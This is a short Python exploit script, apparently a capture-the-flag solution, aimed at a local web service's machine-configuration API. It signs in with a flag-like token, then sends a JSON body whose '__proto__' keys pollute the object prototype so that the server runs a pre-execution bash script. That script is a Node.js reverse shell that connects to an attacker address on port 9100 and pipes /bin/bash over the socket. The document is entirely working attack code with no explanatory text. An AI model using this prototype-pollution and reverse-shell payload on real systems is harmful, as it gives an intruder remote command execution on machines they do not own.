import requests

s = requests.Session()

IP = "192.168.32."
ATTACKER_IP = f"{IP}3"
ATTACKER_PORT = "9100"
PAYLOAD = "node -e '(function(){    var net = require(\"net\"),cp = require(\"child_process\"), sh = cp.spawn(\"/bin/bash\", []);    var client = new net.Socket();    client.connect(" + ATTACKER_PORT + ", \"" + ATTACKER_IP + "\", function(){client.pipe(sh.stdin);sh.stdout.pipe(client); sh.stderr.pipe(client);    });    return /a/; })();'"
url = f"http://localhost:9191"
payload = {
    "machine_id": "pwned",
    "display_name": "TEST",
    "role": "test",
    "status": "running",
    "network_segments": [],
    "service": "test",
    "resources": "test",
    "peers": "test",
    "logging.level": "info",
    "logging.sources": [],
    "__proto__.run_pre_execution_script": True,
    "__proto__.pre_execution_script.flags": 208,
    "__proto__.pre_execution_script.type": "standalone bash",
    "__proto__.pre_execution_script.script": PAYLOAD,
}
headers = {"Authorization": "DCI{3-3e7fdbd7-27d8-4eb2-9b61-7b25cef86853}"}
r = s.post(url + "/api/sign_in", headers=headers)
print(r.json())
r = s.post(url + "/api/config/machine", json=payload).json()
print(r)

payload2 = {"display_name": "TEST2", "role": "test", "status": "running"}

r = s.put(url + "/api/config/machine/TEST", json=payload2).json()
print(r)
